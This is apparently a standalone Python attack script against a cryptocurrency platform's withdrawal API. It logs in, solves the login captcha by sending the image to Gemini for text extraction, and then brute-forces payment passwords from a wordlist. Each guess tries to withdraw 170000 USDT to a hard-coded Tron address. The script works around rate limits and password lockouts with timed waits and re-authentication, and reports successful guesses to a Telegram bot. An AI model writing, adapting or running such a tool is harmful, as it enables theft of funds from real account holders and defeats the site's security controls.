
import requests
import time
import base64
import os
from google import genai
from playwright.sync_api import sync_playwright
from dotenv import load_dotenv
import sys


def getKeysFile(filename):
    with open(filename, 'r') as file:
        return file.read().split()
    
    
def send2Telegram(result:str):

    TOKEN = os.getenv("TOKEN")
    CHAT_ID = os.getenv("CHAT_ID")

    url = f"https://api.telegram.org/bot{TOKEN}/sendMessage"

    data = {
        "chat_id": CHAT_ID,
        "text": result
    }

    response = requests.post(url, data=data, timeout=5)

def get_cookies(url):

    pass

#"\u672a\u767b\u5f55\u6216\u767b\u5f55\u5df2\u8fc7\u671f"

def extract_key(path: str):
    client = genai.Client(api_key=os.getenv("GEMINI_API_KEY"))
    img = client.files.upload(file=path)
    response = client.models.generate_content(
        model="gemini-3.5-flash-lite",
        contents=[img, "Extract text from pic"],
    )
    return response.text

def decoding_img(data):
    img_encoding = data.split(',')
    img = base64.b64decode(img_encoding[1])
    path = 'ExtractTextFromPic.jpeg'
    with open(path, 'wb') as file:
        file.write(img)
    return path
def get_cookies(url):
    with sync_playwright() as p:
        browser =  p.chromium.launch(headless=True)
        context =  browser.new_context()
        page =  context.new_page()
        page.goto(url, wait_until="networkidle")
        cookies = context.cookies()
        browser.close()
    return {c["name"]: c["value"] for c in cookies}

def get_auth(url, cookies):
    token = cookies["XSRF-TOKEN"]
    
    headers = {
        "user-agent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36",
        "origin": url,
        "referer": f"{url}/login",
        "x-csrf-token": token,
    }
    focusURL = f"{url}/api/v1/auth/captcha"
    response = requests.get(focusURL, headers=headers, cookies=cookies, timeout=5)
    key = response.json()["data"]["key"]
    data_img = response.json()["data"]["image"]
    path_img = decoding_img(data_img)
    code = extract_key(path_img)

    focusURL = f"{url}/api/v1/auth/login"
    payload = {
        "account": os.getenv("USERNAME"),
        "password":os.getenv("PASSWORD"),
        "captcha_code": code,
        "captcha_key": key
    }
    
    response = requests.post(focusURL, headers=headers, json=payload, cookies=cookies, timeout=5)
    if response.json()["code"] == 200: return response.json()["data"]["token"]
    return None

    

def checker(url: str, key: str, auth: str, cookies: dict):
    token = cookies.get("XSRF-TOKEN")
    withdraw = f"{url}/api/v1/withdrawal/apply"

    headers = {
        "user-agent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36",
        "origin": url,
        "referer": f"{url}/app/withdrawal",
        "authorization": f"Bearer {auth}",
        "x-csrf-token": token,
    }

    payload = {
        "network": "tron",
        "to_address": "TQ4yq5QTnKQmzrNSnDpsk1HgfwLgqbYonQ",
        "amount_usdt": "170000",
        "payment_password": key
    }
    
    response = requests.post(withdraw, json=payload, headers=headers, cookies=cookies, timeout=5)
    return response.json()

try:
    load_dotenv()
    url = os.getenv("URL")
    keys = getKeysFile(sys.argv[1])
    i = 0
    active_auth = True
    active_token = True
    attempt = 0
    while(i < len(keys)):
        key = keys[i]
        if active_auth: 
            cookies = get_cookies(url)
            auth = get_auth(url, cookies)
        elif active_token: cookies = get_cookies(url)
        active_auth = False
        active_token = False

        if auth is None:
            time.sleep(1)
            continue
        
        response = checker(url, key, auth, cookies)
        print(response, ' | ', key)
        code = response["code"]
        msg = response["message"]
        if msg == "Too Many Attempts.":attempt += 1
        attempt = (attempt + 1) if msg == "Too Many Attempts." else 0
        timeout = 1
        match (code, msg):
            case (400, "auth.errors.paymentPasswordInvalid"):
                i += 1
            case (400, "auth.errors.paymentPasswordLocked"):
                timeout = 300
            case (401, "页面已过期，请刷新后重试"):
                active_token = True
            case (401, "未登录或登录已过期"):
                active_auth = True
            case (429, "Too Many Attempts."):
                timeout = attempt * 5
            case (_, _):
                msg = response["message"]
                send2Telegram(f'{response} {key}')
                i += 1
        time.sleep(timeout)

except Exception as e:
    print(type(e).__name__, ' | Error!, ', e)